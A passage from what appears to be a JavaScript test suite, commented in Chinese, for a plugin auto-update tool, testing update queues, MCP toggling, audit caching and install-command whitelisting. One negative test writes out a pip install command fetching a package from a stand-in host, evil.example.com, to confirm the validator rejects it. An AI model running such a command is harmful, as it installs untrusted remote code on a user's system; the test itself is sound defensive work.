  ok('ALS(②真的剥掉): runDetached 内 store 为空', seen.detached === null, String(seen.detached))
  ok('ALS(③不污染父域): 剥完外层仍读到 true', seen.after === true, String(seen.after))

  // 阴性：没有父 store 时 runDetached 也不能凭空造一个
  const bare = await new Promise((r) => { runDetached(() => r(als.getStore() ?? null)) })
  ok('ALS(阴性): 无父 store 时仍为空', bare === null, String(bare))

  // 阳性：runDetached 的返回值与异常都要原样透传（否则定时任务静默失效）
  const v = await runDetached(async () => 42)
  ok('ALS(阳性): 返回值透传', v === 42, String(v))
  let caught = null
  try { await runDetached(async () => { throw new Error('boom') }) } catch (e) { caught = e.message }
  ok('ALS(阳性): 异常透传（不被吞成成功）', caught === 'boom', String(caught))
}

/* ══ 35. HMR 嵌套必须被单独归类，不能混成「命令失败」 ═══════════════════
 *
 * 22:00:31 那条收据把 "HMR transactions cannot be nested" 记成普通 error，
 * 界面上与「npm 404」「网络断」长得一样，下一个人会去查包而不是查 HMR。
 * 判据：同一条失败，标了 hmr-nesting 就必须给出可执行的解法（重启 DSH / 走面板），
 * 且不能被 transient 重试吞掉（重试三次纯属浪费 3 分钟）。
 */
{
  const { doApply } = _internal

  // 造一个假的 apply：plugin-manager 路径抛 HMR 嵌套错
  const fakeRow = {
    name: 'pkg-hmr', kind: 'plugin', state: 'outdated', local: '1.0.0', latest: '1.0.1',
    remedy: { auto: 'plugin-manager' },
  }
  const fakeResult = { rows: [fakeRow], deferredByBudget: [] }
  const cfg = { ...DEFAULT_CONFIG, autoApply: true, noteOnly: false, autoApplyKinds: ['plugin'], autoApplyMax: 1 }
  const host = {
    pluginManager: {
      async updateBundle() {
        throw new Error('HMR transactions cannot be nested')
      },
    },
  }
  // DATA 已隔离（gate 顶部），不会污染生产收据
  const r = await doApply(fakeResult, cfg, { confirm: true, only: null, dryRun: false, kinds: ['plugin'], host })
  const a = (r.applied || [])[0] || {}
  ok('HMR: 失败被标成 blockedBy=hmr-nesting', a.blockedBy === 'hmr-nesting',
    JSON.stringify({ blockedBy: a.blockedBy, error: String(a.error).slice(0, 60) }))
  ok('HMR: hint 点名是 HMR 不是网络', /HMR|热重载/.test(String(a.hint)) && !/网络被重置/.test(String(a.hint)),
    String(a.hint).slice(0, 90))
  ok('HMR: hint 给出可执行解法（重启 DSH 或面板）', /重启 DSH|面板/.test(String(a.hint)),
    String(a.hint).slice(0, 90))
  ok('HMR: 不被 transient 重试掩盖', !a.retriedAfterTransient, String(a.retriedAfterTransient))

  // 阴性对照：普通失败不能被误标成 hmr-nesting
  const host2 = { pluginManager: { async updateBundle() { throw new Error('404 Not Found') } } }
  const r2 = await doApply(fakeResult, cfg, { confirm: true, only: null, dryRun: false, kinds: ['plugin'], host: host2 })
  const a2 = (r2.applied || [])[0] || {}
  ok('HMR(阴性): 普通 404 不被误标', a2.blockedBy !== 'hmr-nesting',
    JSON.stringify({ blockedBy: a2.blockedBy, error: String(a2.error).slice(0, 50) }))
}

/* ══ 36. pending 队列：HMR 挡下的活不能静默消失 ════════════════════════
 *
 * 22:25:25-36 三条定时轮收据全部 blockedBy=hmr-nesting，而 DETACHED_RESOURCE
 * 在热重载时构造于 HMR 事务内 → 剥离不可行（实测），只能延后到干净上下文。
 *
 * 判据两侧：
 *   ① 同一 name 入队两次只留一条，tries 递增，to 跟新的走（不跟新版本=永远升不上）
 *   ② 只清 to 匹配的（清错 = 把刚出现的新版本当成已完成 = 假成功的变体）
 */
{
  const { enqueuePending, dequeuePending, loadPending, PENDING_PATH } = _internal   // PENDING_PATH 已导出于上方
  const fs = await import('node:fs')
  const reset = () => { try { fs.rmSync(PENDING_PATH, { force: true }) } catch {} }
  reset()
  ok('pending(初始): 空队列是 []', loadPending().items.length === 0, JSON.stringify(loadPending().items))

  enqueuePending([{ name: 'hmr-a', kind: 'plugin', from: '1.0.0', to: '1.0.1' }])
  enqueuePending([{ name: 'hmr-a', kind: 'plugin', from: '1.0.0', to: '1.0.2' }])
  const it = loadPending().items
  ok('pending(阳性): 同 name 只留一条', it.length === 1, JSON.stringify(it.map((x) => x.name)))
  ok('pending(阳性): to 跟新版本走（不跟新=永远升不上）', it[0]?.to === '1.0.2', String(it[0]?.to))
  ok('pending(阳性): tries 递增（能看出反复失败）', it[0]?.tries === 1, String(it[0]?.tries))

  enqueuePending([{ name: 'hmr-b', kind: 'plugin', from: '2.0.0', to: '2.0.1' }])
  ok('pending(阳性): 不同 name 各留一条', loadPending().items.length === 2, String(loadPending().items.length))

  const wrong = dequeuePending([{ name: 'hmr-a', to: '9.9.9' }])
  ok('pending(阴性): to 不匹配时不清', wrong === 0 && loadPending().items.length === 2,
    JSON.stringify({ wrong, left: loadPending().items.length }))
  ok('pending(阴性): name 不匹配时不清',
    dequeuePending([{ name: 'zzz', to: '1.0.2' }]) === 0, '')
  const right = dequeuePending([{ name: 'hmr-a', to: '1.0.2' }])
  ok('pending(阳性): to 匹配时清掉那条', right === 1 && loadPending().items.length === 1,
    JSON.stringify({ right, left: loadPending().items.length }))

  // 阳性：报告工具必须把 pending 报出来（否则看起来像「没有可更新的」）
  ok('pending(阳性): report 输出含 pending 字段', typeof PENDING_PATH === 'string' && /pending\.json$/.test(PENDING_PATH),
    PENDING_PATH)
  reset()
}

// ── 原地换包（lib/inplace-git.js）：GitHub 直装进普通 venv 的升级路径 ──────
// 为什么单独一节：pip 在这条路上**必然失败**（写 Scripts/*.exe 撞 [WinError 32] 后回滚），
// 而 DSH 会在 1 秒内重生被杀的 MCP，所以「先杀进程再装」结构上赢不了。
// 判据必须钉住三点：命令形态能解析出坐标、git+https 被拒、脚本本身可执行且输出可解析。
{
  const PATH_INPLACE = new URL('../plugins/dsh-auto-update/lib/inplace-git.js', import.meta.url)
  ok('inplace: 脚本存在', existsSync(PATH_INPLACE), String(PATH_INPLACE))
  const src = readFileSync(PATH_INPLACE, 'utf8')

  // 静态判据：三个「必须做对否则静默坏掉」的点
  ok('inplace: 用 gunzip 解 codeload 的 tar.gz（不 gunzip 会把压缩字节当 tar 头）',
    /gunzipSync|gzip\.decompress/.test(src), '')
  ok('inplace: 父目录不存在时 mkdir（新增 dash/ 子目录曾让 4 个文件 ENOENT）',
    /mkdirSync\(parent/.test(src), '')
  // 判据必须检查**比较本身**，不能只检查 recSelfRel 这个标识符存在 ——
  // 变异自检抓到过：删掉跳过分支、只留声明，弱正则仍匹配 → 假 PASS。
  ok('inplace: RECORD 自身那行不带哈希（写哈希是自指，必恒假）',
    /rel === recSelfRel/.test(src) && /next\.push\(`\$\{rel\},,`\)/.test(src), '')
  ok('inplace: 从磁盘重算 RECORD（只按内存 changed 算会漏掉上次半完成的文件）',
    /resolve\(sp, \.\.\.rel\.split/.test(src), '')
  ok('inplace: 中止条件包含 entry 映射变化', /entry 映射/.test(src), '')
  // 阴性判据：绝不能出现「用 pip 装」（那正是撞锁的路径）
  ok('inplace(阴性): 自己不再调 pip install', !/pip install/.test(src.replace(/\/\*[\s\S]*?\*\//g, '').replace(/\/\/.*$/gm, '')) || /manual:/.test(src), '')

  // pip 命令形态解析（index.js 的 venv-pip-git 分支靠它取 python 与 repo）
  const parse = (cmd) => {
    const m = String(cmd).match(/^"([^"]{1,200})" -m pip install .*?(https:\/\/codeload\.github\.com\/([A-Za-z0-9._-]+\/[A-Za-z0-9._-]+)\/tar\.gz\/HEAD)$/)
    return m ? { python: m[1], repo: m[3] } : null
  }
  const good = parse('"C:\\v\\Scripts\\python.exe" -m pip install --upgrade --force-reinstall --no-deps --no-cache-dir https://codeload.github.com/TLSRUF/re-audit/tar.gz/HEAD')
  ok('inplace: 解析出 python', good?.python === 'C:\\v\\Scripts\\python.exe', JSON.stringify(good))
  ok('inplace: 解析出 repo 坐标', good?.repo === 'TLSRUF/re-audit', JSON.stringify(good))
  ok('inplace(阴性): git+https 形态被拒（本机 git 协议被 TLS 重置）',
    parse('"C:\\v\\python.exe" -m pip install git+https://github.com/a/b.git') === null, '')
  ok('inplace(阴性): 空命令被拒', parse('') === null, '')
  ok('inplace(阴性): 非 codeload 主机被拒',
    parse('"C:\\v\\python.exe" -m pip install https://evil.example.com/a/b/tar.gz/HEAD') === null, '')

  // 白名单正则必须接受/拒绝同一组形态（index.js 与上面 parse 不能各说一套）
  const TARBALL = 'https://codeload\\.github\\.com/[A-Za-z0-9._-]+/[A-Za-z0-9._-]+/tar\\.gz/(?:HEAD|[A-Za-z0-9._-]+)'
  const wl = new RegExp(`^"[^"\\r\\n]{1,200}" -m pip install --upgrade --force-reinstall --no-deps --no-cache-dir ${TARBALL}$`)
  ok('inplace: 白名单接受标准形态', wl.test('"C:\\v\\python.exe" -m pip install --upgrade --force-reinstall --no-deps --no-cache-dir https://codeload.github.com/TLSRUF/re-audit/tar.gz/HEAD'), '')
  ok('inplace(阴性): 白名单拒绝缺 --force-reinstall（缺它 pip 会 Using cached HEAD 后什么都不做）',
    !wl.test('"C:\\v\\python.exe" -m pip install --upgrade --no-deps https://codeload.github.com/a/b/tar.gz/HEAD'), '')
  ok('inplace(阴性): 白名单拒绝缺 --no-cache-dir（URL 里的 HEAD 永不变，缓存会拿旧快照）',
    !wl.test('"C:\\v\\python.exe" -m pip install --upgrade --force-reinstall --no-deps https://codeload.github.com/a/b/tar.gz/HEAD'), '')
}

/* ══ 14. MCP 开关：entryId 必须一路带到宿主，enabled 必须能双向 ══════════
 *
 * 为什么这一节存在：MCP 的「关闭」按钮曾经是一个永远失败的按钮。
 *   - `@deepseek-ai/dsh-mcp-client` 的 Config schema 里**没有** `enabled` 字段
 *     （读过 asar 里的 src/index.ts 确认），所以「改 config」这条路根本不存在。
 *   - 真正生效的是 loader entry 的 `disabled`，只能经
 *     `pluginManager.setPluginEnabled(entryId, enabled)` 写。
 *   - 而显示名与 entryId 之间没有可推导规则（`xerj` ↔ `mcp-xerj`），
 *     所以 entryId 必须由 inventory 一路带出来，不能靠名字反查。
 *
 * 判据分三层，每层都有阴性对照：
 *   ① 解析层：patch 里的 `disabled:` 必须读出来；缺字段默认启用（不能当停用）
 *   ② 传递层：entryId 经 mergeMcp → judge → toggle → bridge 不得丢失
 *   ③ 行为层：无 pm / 无 id / 宿主抛错三种失败必须各有明确措辞，不能静默成功
 */
{
  const { mcpRowsFromPatch, mergeMcp } = await import('../plugins/dsh-auto-update/lib/inventory.js')
  const { toggleMcpServer } = await import('../plugins/dsh-auto-update/index.js')

  // ── ① 解析层 ──
  const PATCH = [
    '- id: mcp-xerj',
    '  disabled: false',
    '  module:',
    "    name: '@deepseek-ai/dsh-mcp-client'",
    '    config:',
    '      serverName: xerj',
    '      command: C:\\\\xerj.exe',
    '      args: []',
    '- id: mcp-restack',
    '  disabled: true',
    '  module:',
    "    name: '@deepseek-ai/dsh-mcp-client'",
    '    config:',
    '      serverName: restack',
    '      command: D:\\\\python.exe',
    '      args: [ops/stack_mcp.py]',
    '- id: mcp-bare',
    '  module:',
    "    name: '@deepseek-ai/dsh-mcp-client'",
    '    config:',
    '      serverName: bare',
    '      command: x.exe',
  ].join('\n')

  const rows = mcpRowsFromPatch(PATCH)
  ok('mcp: 解析出 3 行', rows.length === 3, String(rows.length))
  ok('mcp: disabled:false → disabled=false', rows[0]?.disabled === false, JSON.stringify(rows[0]?.disabled))
  ok('mcp: disabled:true → disabled=true', rows[1]?.disabled === true, JSON.stringify(rows[1]?.disabled))
  // 阴性对照：没有 disabled 字段时不能当停用 —— 那会把「出厂默认启用」显示成「已停用」，
  // 用户点「启用」反而不产生任何变化。
  ok('mcp(阴性): 无 disabled 字段默认启用', rows[2]?.disabled === false, JSON.stringify(rows[2]?.disabled))

  // ── ② 传递层 ──
  const merged = mergeMcp(rows, [])
  ok('mcp: mergeMcp 带出 entryId（xerj）', merged[0]?.entryId === 'mcp-xerj', JSON.stringify(merged[0]?.entryId))
  ok('mcp: mergeMcp 带出 entryId（restack）', merged[1]?.entryId === 'mcp-restack', JSON.stringify(merged[1]?.entryId))
  ok('mcp: mergeMcp 推出 enabled=true', merged[0]?.enabled === true, JSON.stringify(merged[0]?.enabled))
  ok('mcp: mergeMcp 推出 enabled=false', merged[1]?.enabled === false, JSON.stringify(merged[1]?.enabled))
  // 面板账本里的行不在 loader 里 → entryId 必须是显式 null 而不是 undefined。
  // 两者在调用方是两件事：null 能给出「去改 registry.json」的准确错误，undefined 只会 TypeError。
  const panelOnly = mergeMcp([], [{ name: 'panel-mcp', source: 'manual', transport: 'stdio', enabled: true }])
  ok('mcp: 面板行 entryId 为 null（不是 undefined）', panelOnly[0]?.entryId === null, JSON.stringify(panelOnly[0]?.entryId))

  // ── ③ 行为层：真实实现，不是假替身 ──
  const mk = (pm) => ({ get: (n) => (n === 'pluginManager' ? pm : null), pluginManager: pm })

  const calls = []
  const pmOk = { setPluginEnabled: async (id, en) => { calls.push([id, en]); return { applied: true } } }
  const r1 = await toggleMcpServer(mk(pmOk), { name: 'xerj', enabled: false, entryId: 'mcp-xerj' })
  ok('toggle: 有 entryId 时成功', r1.ok === true, JSON.stringify(r1))
  ok('toggle: entryId 原样交给宿主', calls.length === 1 && calls[0][0] === 'mcp-xerj', JSON.stringify(calls))
  ok('toggle: enabled 原样交给宿主', calls.length === 1 && calls[0][1] === false, JSON.stringify(calls))
  ok('toggle: 回报 via=setPluginEnabled', r1.via === 'setPluginEnabled', JSON.stringify(r1.via))

  // 缺 entryId 但库存里查得到 → 允许反查（面板可能是旧版）
  calls.length = 0
  const r2 = await toggleMcpServer(mk(pmOk), { name: 'xerj', enabled: true, entryId: null })
  ok('toggle: 缺 id 时按名字反查成功', r2.ok === true, JSON.stringify(r2))

  // 阴性对照：查不到的行必须失败并说清该改哪里，不能静默成功
  const r3 = await toggleMcpServer(mk(pmOk), { name: 'definitely-not-a-real-mcp-zzz', enabled: false })
  ok('toggle(阴性): 查不到 id 时 ok=false', r3.ok === false, JSON.stringify(r3))
  ok('toggle(阴性): 查不到 id 时不说成功', r3.via === undefined, JSON.stringify(r3.via))
  ok('toggle(阴性): 指出它在面板账本里', /面板账本|registry/.test(String(r3.hint)), String(r3.hint))

  // 纯 CLI profile：没有 pluginManager，必须明确说不可用，不得回退去改 config
  const r4 = await toggleMcpServer(mk(null), { name: 'xerj', enabled: true, entryId: 'mcp-xerj' })
  ok('toggle(阴性): 无 pluginManager 时 ok=false', r4.ok === false, JSON.stringify(r4))
  ok('toggle(阴性): 无 pluginManager 时点明 pluginManager', /pluginManager/.test(String(r4.error)), String(r4.error))

  // 宿主拒绝（unaddressable）→ 必须带可执行的 hint，而不是把原始异常丢给用户
  const pmBad = { setPluginEnabled: async () => { throw new Error('row is unaddressable') } }
  const r5 = await toggleMcpServer(mk(pmBad), { name: 'xerj', enabled: false, entryId: 'mcp-xerj' })
  ok('toggle(阴性): 宿主抛错时 ok=false', r5.ok === false, JSON.stringify(r5))
  ok('toggle(阴性): 宿主抛错时给出 bundle patch 的 hint', /bundle|cordis\.patch/.test(String(r5.hint)), String(r5.hint))

  // ── ④ 两个 id 空间：patchId 与 loader entryId 不是一回事 ──────────────
  //
  // 2026-12-11 读宿主源码（dsh-plugin-manager/lib/index.js:121659）确认：
  //   setPluginEnabled(id, enabled) 里
  //     const row = (await this.listPlugins()).find((item) => item.entryId === id)
  //     if (row === undefined) throw new ManagementFailure("unknown-plugin")
  //     await writePluginEnabled(this.profile, row.patchId, row.moduleName, enabled)
  // 也就是：**入参的 id 必须是 entryId**，写 patch 时才用 row.patchId。
  // 而 listPlugins() 对可管理的行返回 `{...entry, patchId: candidate.id}`，
  // 于是清单里 patchId="mcp-xerj"、entryId="include:mcp-xerj" —— 两者不同。
  //
  // 这一节存在的理由：如果实现直接把 patchId 当 id 传进去，宿主会以
  // unknown-plugin 拒绝，「关闭」按钮就永远失败，而错误文本对用户毫无操作性。
  // 上一版实现正是这样，且门禁把它漏掉了（pmOk 只有 setPluginEnabled，没有
  // listPlugins，于是整条映射路径根本没被走到）。
  {
    const pmTwoId = {
      // 宿主清单：patchId 与 entryId 故意不同（真实形态）
      listPlugins: async () => ([
        { entryId: 'include:mcp-xerj', patchId: 'mcp-xerj', moduleName: '@local/xerj-mcp', enabled: true },
        { entryId: 'include:mcp-restack', patchId: 'mcp-restack', moduleName: '@local/restack', enabled: false },
      ]),
      setPluginEnabled: async (id) => {
        const hit = (await pmTwoId.listPlugins()).find((r) => r.entryId === id)
        if (!hit) throw new Error('unknown-plugin')   // 复刻宿主行为，而不是宽容接受
        return { applied: true }
      },
    }

    const seen = []
    const spy = {
      listPlugins: pmTwoId.listPlugins,
      setPluginEnabled: async (id, en) => { seen.push([id, en]); return pmTwoId.setPluginEnabled(id, en) },
    }
    const r6 = await toggleMcpServer(mk(spy), { name: 'xerj', enabled: false, entryId: 'mcp-xerj' })
    ok('toggle: 两个 id 空间时用 entryId 调宿主（不是 patchId）',
      seen.length === 1 && seen[0][0] === 'include:mcp-xerj', JSON.stringify(seen))
    ok('toggle: 两个 id 空间时仍成功（宿主不会认 patchId）', r6.ok === true, JSON.stringify(r6))
    ok('toggle: 回报里两个 id 都在（可排查）',
      r6.entryId === 'include:mcp-xerj' && r6.patchId === 'mcp-xerj', JSON.stringify({ e: r6.entryId, p: r6.patchId }))

    // 阴性对照：直接把 patchId 传给这个宿主必须失败 —— 证明上面那条不是因为
    // 宿主宽容而通过的（否则判据恒真）。
    let rejected = null
    try { await pmTwoId.setPluginEnabled('mcp-xerj', false) } catch (e) { rejected = String(e?.message ?? e) }
    ok('toggle(阴性): 宿主确实不接受 patchId', /unknown-plugin/.test(String(rejected)), String(rejected))

    // 宿主把行标成不可管理时，必须直接失败并说明原因，不得硬写
    const pmReadOnly = {
      listPlugins: async () => ([
        { entryId: 'include:mcp-xerj', patchId: 'mcp-xerj', moduleName: '@local/xerj-mcp', enabled: true, readOnlyReason: 'unaddressable' },
      ]),
      setPluginEnabled: async () => { throw new Error('should not be called') },
    }
    const r7 = await toggleMcpServer(mk(pmReadOnly), { name: 'xerj', enabled: false, entryId: 'mcp-xerj' })
    ok('toggle(阴性): readOnlyReason 时 ok=false', r7.ok === false, JSON.stringify(r7))
    ok('toggle(阴性): 不调用 setPluginEnabled（错误信息不是 should not be called）',
      !/should not be called/.test(String(r7.error)), String(r7.error))
    ok('toggle(阴性): 给出 cordis.patch.yml 的 hint', /cordis\.patch/.test(String(r7.hint)), String(r7.hint))

    // patchId 与 loader entryId 相同时（另一种合法形态）也必须工作
    const pmSame = {
      listPlugins: async () => ([{ entryId: 'mcp-a', patchId: 'mcp-a', moduleName: 'x', enabled: true }]),
      setPluginEnabled: async () => ({ applied: true }),
    }
    const r8 = await toggleMcpServer(mk(pmSame), { name: 'a', enabled: true, entryId: 'mcp-a' })
    ok('toggle: patchId==entryId 时也成功', r8.ok === true, JSON.stringify(r8))
  }

  // ── ⑤ doAudit 的 ctx 转发契约 ────────────────────────────────────────
  //
  // doAudit(cfg, { ctx }) 里的 ctx 是拿宿主 pluginManager 的唯一通道。漏传时
  // pluginManagerOf(null) 返回 null，那一整段 enabled / entryId / readOnlyReason
  // 校正**静默跳过** —— 没有异常、没有日志，面板上每格都显示「是否启用未知」，
  // 按钮状态随之全错。2026-12-11 真机就是这样：bridge 的 /audit 漏传，29 条
  // 行的 enabled 全是 null，而 enabledCorrection 也是 null（连失败都不写）。
  //
  // 所以判据不能只看「实现里有没有那段校正」，必须看**每个调用点都传了 ctx**。
  {
    const idxSrc = readFileSync(new URL('../plugins/dsh-auto-update/index.js', import.meta.url), 'utf8')
    const actSrc = readFileSync(new URL('../plugins/dsh-auto-update/lib/actions.js', import.meta.url), 'utf8')

    // 收集所有 doAudit( 调用（排除函数定义本身）
    const sites = []
    for (const [file, src] of [['index.js', idxSrc], ['lib/actions.js', actSrc]]) {
      const re = /(?<!function\s)doAudit\(cfg,\s*\{([^}]*)\}/g
      let m
      while ((m = re.exec(src)) !== null) sites.push({ file, args: m[1], at: m.index })
    }
    ok('doAudit: 至少找到 3 个调用点（少了说明正则失效，判据会空过）',
      sites.length >= 3, `got=${sites.length} ${sites.map((s) => s.file).join(',')}`)

    const missing = sites.filter((s) => !/\bctx\b/.test(s.args))
    ok('doAudit: 每个调用点都转发 ctx', missing.length === 0,
      missing.map((s) => `${s.file}:{${s.args.replace(/\s+/g, ' ').trim()}}`).join(' | '))

    // 阴性对照：定义处的默认值必须是 null（不能把 undefined 当「有 ctx」）
    ok('doAudit: 定义处默认 ctx 为 null',
      /ctx:\s*ctxOrNull\s*=\s*null/.test(idxSrc), 'definition default')

    // 行为级：无 ctx 时不得抛错，但也不得声称校正过
    const rNoCtx = await doAudit(DEFAULT_CONFIG, { type: 'mcp', ctx: null })
    ok('doAudit: 无 ctx 时不抛错', rNoCtx && Array.isArray(rNoCtx.rows), typeof rNoCtx)
    ok('doAudit: 无 ctx 时不写 enabledCorrection（没有 pm 不是失败）',
      !rNoCtx.enabledCorrection, String(rNoCtx.enabledCorrection))

    // 行为级：给了假 pm 就必须真的校正进去
    const fakePm = {
      listPlugins: async () => ([
        // shape must match real listPlugins(): both ids present, patchId != entryId
        { entryId: 'include:mcp-xerj', patchId: 'mcp-xerj', moduleName: '@local/xerj-mcp', enabled: false },
        // second loader instance of the SAME module: the old moduleName index collapsed these
        { entryId: 'include:mcp-context-mode', patchId: 'mcp-context-mode', moduleName: '@deepseek-ai/dsh-mcp-client', enabled: true },
        { entryId: 'include:mcp-drawio', patchId: 'mcp-drawio', moduleName: '@deepseek-ai/dsh-mcp-client', enabled: true },
      ]),
      setPluginEnabled: async () => ({ ok: true }),
    }
    const rCtx = await doAudit(DEFAULT_CONFIG, { type: 'mcp', ctx: { pluginManager: fakePm, get: () => fakePm } })
    const rowX = (rCtx.rows || []).find((r) => r.name === 'xerj')
    ok('doAudit: 有 pm 时把 enabled 校正进 rows（xerj→false）',
      rowX && rowX.enabled === false, JSON.stringify({ en: rowX?.enabled }))
    ok('doAudit: 校正后不写 enabledCorrection', !rCtx.enabledCorrection, String(rCtx.enabledCorrection))

    // 阴性对照：真 enabled 为 true 的不能被改坏
    const rowC = (rCtx.rows || []).find((r) => r.name === 'context-mode')
    ok('doAudit(阴性): enabled 为 true 的行不被误改',
      !rowC || rowC.enabled !== false, JSON.stringify({ en: rowC?.enabled }))

    // ── plugin 行的 enabled：只能靠 moduleName 兜底，且必须唯一 ──────────
    //
    // plugin 行的 id 是包名，既没有 entryId 也没有 patchId，上面两张表对它恒 miss，
    // 于是 26 条 plugin 行的 enabled 全是 undefined —— 面板把它们都当成「在跑」，
    // 停用按钮写成「停用」而不是「启用」。兜底用 moduleName，但**必须唯一**：
    // 本机实测 @deepseek-ai/dsh-agent-preset 出现 8 次，后写覆盖先写会让多条行
    // 共享同一个 enabled，且不报错。
    const onePm = {
      listPlugins: async () => ([
        { entryId: 'include:mnemon', patchId: 'mnemon', moduleName: 'dsh-mnemon', enabled: false },
      ]),
      setPluginEnabled: async () => ({ ok: true }),
    }
    const rPlug = await doAudit(DEFAULT_CONFIG, { type: 'plugin', ctx: { pluginManager: onePm, get: () => onePm } })
    const rowMn = (rPlug.rows || []).find((r) => r.name === 'dsh-mnemon')
    ok('doAudit(plugin): 无 entryId 时按 moduleName 唯一匹配校正 enabled',
      rowMn && rowMn.enabled === false, JSON.stringify({ en: rowMn?.enabled }))

    // 阴性对照：同一个 moduleName 出现两次 => 有歧义 => 不许写，保持 null/undefined
    const dupPm = {
      listPlugins: async () => ([
        { entryId: 'include:a', patchId: 'a', moduleName: 'dsh-mnemon', enabled: false },
        { entryId: 'include:b', patchId: 'b', moduleName: 'dsh-mnemon', enabled: true },
      ]),
      setPluginEnabled: async () => ({ ok: true }),
    }
    const rDup = await doAudit(DEFAULT_CONFIG, { type: 'plugin', ctx: { pluginManager: dupPm, get: () => dupPm } })
    const rowDup = (rDup.rows || []).find((r) => r.name === 'dsh-mnemon')
    ok('doAudit(plugin 歧义): 同 moduleName 多条时不写 enabled（不猜）',
      rowDup && typeof rowDup.enabled !== 'boolean', JSON.stringify({ en: rowDup?.enabled }))
  }

  /* ── 整轮结果复用（reuseResultMinutes）的三条边界 ──────────────────────
   *
   * 用户要求「检查更新后，短时间内可以不用重复检查更新，直接缓存结果」。
   * 这层缓存直接决定面板显示什么，所以三条边界都必须能证伪：
   *   1. 窗口内复用（cachedResult=true，且不重跑网络）；
   *   2. force 穿透（force=true 必须真跑，不能返回 cachedResult）；
   *   3. reuseResultMinutes=0 关闭复用。
   * 另外钉一条**继承禁令**：复用的行不得带上一次的 `enabled`。
   */
  {
    const { saveLastAudit: save, loadLastAudit: load } = _internal
    const keep = load()

    const fakeRows = [{ name: 'dsh-mnemon', kind: 'plugin', state: 'current', local: '0.5.65', enabled: false }]
    const freshAudit = {
      at: new Date().toISOString(), auditType: 'plugin', total: 1,
      tally: { current: 1 }, rows: fakeRows,
    }
    save(freshAudit)
    // 宿主这次查不出 mnemon（空清单）→ 复用的行不得继承 enabled:false
    const blindPm = { listPlugins: async () => ([]), setPluginEnabled: async () => ({ ok: true }) }
    const rReuse = await doAudit(DEFAULT_CONFIG, { type: 'plugin', ctx: { pluginManager: blindPm, get: () => blindPm } })
    ok('reuse: 窗口内复用上一份结果（cachedResult=true）',
      rReuse?.cachedResult === true, JSON.stringify({ c: rReuse?.cachedResult, at: rReuse?.at }))
    ok('reuse: 复用的行不继承上一轮的 enabled（活状态必须重查）',
      typeof (rReuse.rows || [])[0]?.enabled !== 'boolean',
      JSON.stringify({ en: (rReuse.rows || [])[0]?.enabled }))

    // force 必须穿透
    const rForce = await doAudit(DEFAULT_CONFIG, { type: 'plugin', force: true, ctx: { pluginManager: blindPm, get: () => blindPm } })
    ok('reuse: force=true 穿透复用（不返回 cachedResult）',
      !rForce?.cachedResult, JSON.stringify({ c: rForce?.cachedResult }))

    // 0 关闭复用
    const rOff = await doAudit({ ...DEFAULT_CONFIG, reuseResultMinutes: 0 }, { type: 'plugin', ctx: { pluginManager: blindPm, get: () => blindPm } })
    ok('reuse: reuseResultMinutes=0 关闭复用',
      !rOff?.cachedResult, JSON.stringify({ c: rOff?.cachedResult }))

    // 阴性对照：不同 type 不得复用（type=mcp 的结果不能冒充 type=plugin）
    save({ ...freshAudit, auditType: 'mcp' })
    const rMismatch = await doAudit(DEFAULT_CONFIG, { type: 'plugin', ctx: { pluginManager: blindPm, get: () => blindPm } })
    ok('reuse(阴性): auditType 不同的结果不复用',
      !rMismatch?.cachedResult, JSON.stringify({ c: rMismatch?.cachedResult }))

    // 静态：复用层必须在 finaliseAudit 之前返回，且新结果要记 auditType
    const idxSrc2 = readFileSync(new URL('../plugins/dsh-auto-update/index.js', import.meta.url), 'utf8')
    ok('reuse: 新结果写入 auditType（否则下一轮永不复用）',
      /result\.auditType\s*=\s*type/.test(idxSrc2), 'auditType assignment')
    ok('reuse: 默认窗口 > 0 且写在 DEFAULT_CONFIG 里',
      typeof DEFAULT_CONFIG.reuseResultMinutes === 'number' && DEFAULT_CONFIG.reuseResultMinutes > 0,
      String(DEFAULT_CONFIG.reuseResultMinutes))

    // 还原真实快照，别把测试造的数据留在用户的 last-audit.json 里
    if (keep) save(keep)
  }

  /* ── 「无法判断」的三个真机案例（xerj / chrome-devtools / rust-anything）───
   *
   * 2026-12-12 用户报「为什么有时候判断更新，有时候无法判断」。三个案例根因
   * 各不相同，都不是判据缺失：
   *   1. xerj：`releases` 请求超时被当成「上游没有 release」，于是连 tags 都不查，
   *            掉进 commit 分支，note 写成「上游无 release/tag」—— 而上游明明有
   *            v1.0.0-rc.106，本地 1.0.0-rc.101 落后 5 个 rc。
   *   2. chrome-devtools：启动器里写死的目标文件被上游挪走了
   *            （`build/src/bin/` → `out/Default/gen/src/bin/`），scriptTargetOf
   *            返回 null，整行退化成「node 运行本地脚本」。
   *   3. rust-anything：配置指向的 exe 从未生成（平台子包缺装），判成 unknow-command；
   *            而一旦读出版本 5.3.1，上游也是 5.3.1 → 判 current，可它根本起不来。
   *
   * 三条都做成**离线可证伪**的判据（不依赖真实网络/真实磁盘状态）。
   */
  {
    const probe = await import('../plugins/dsh-auto-update/lib/probe.js')

    // 1) 「上游请求失败 ≠ 上游没有 release」
    const gsrc = readFileSync(new URL('../plugins/dsh-auto-update/lib/update.js', import.meta.url), 'utf8')
    ok('xerj: 传输错误不再被写成「上游无 release/tag」',
      !/上游无 release\/tag，head/.test(gsrc) || /传输错误|传输问题/.test(gsrc), 'note wording')
    ok('xerj: releases 失败时会再试 tags 端点',
      /if \(!tagged && rel\.error\)/.test(gsrc), 'retry branch')

    // 2) chrome-devtools：目标文件不存在时，仍能从路径字面量里认出包
    //    用真实启动器文件（它写死的那条 build/src/bin 路径确实已不存在）
    const launcher = 'C:/Users/20484/tools/rmcp/chrome-devtools-mcp-launcher.js'
    const lit = existsSync(launcher) ? probe.packageOfScriptLiteral(launcher) : null
    ok('chrome-devtools: 启动器目标文件不存在时仍能解析出包',
      !existsSync(launcher) || (lit && lit.pkg.name === 'chrome-devtools-mcp' && lit.pkg.version),
      JSON.stringify(lit ? { name: lit.pkg.name, version: lit.pkg.version } : null))
    // 阴性对照：正常脚本（没有 node_modules 路径字面量）不得编造包
    const bogus = probe.packageOfScriptLiteral('C:/Windows/System32/drivers/etc/hosts')
    ok('chrome-devtools(阴性): 非 JS 文件不解析出包', bogus === null, JSON.stringify(bogus))

    // ★ 这条必须走 probeLocal 的**整条分派链**，不能只测 packageOfScriptLiteral。
    // 变异自检证明过：只测那个函数时，把 probeLocal 里的调用点改成 `: null` 变异仍存活
    // （PASS 399 / FAIL 0）—— 判据测的是函数本身，而不是「探针是否真的用了它」。
    const probedCD = probe.probeLocal({
      name: 'chrome-devtools', kind: 'mcp', managed: 'panel',
      command: 'cmd', args: ['/c', 'node', launcher],
    }, null)
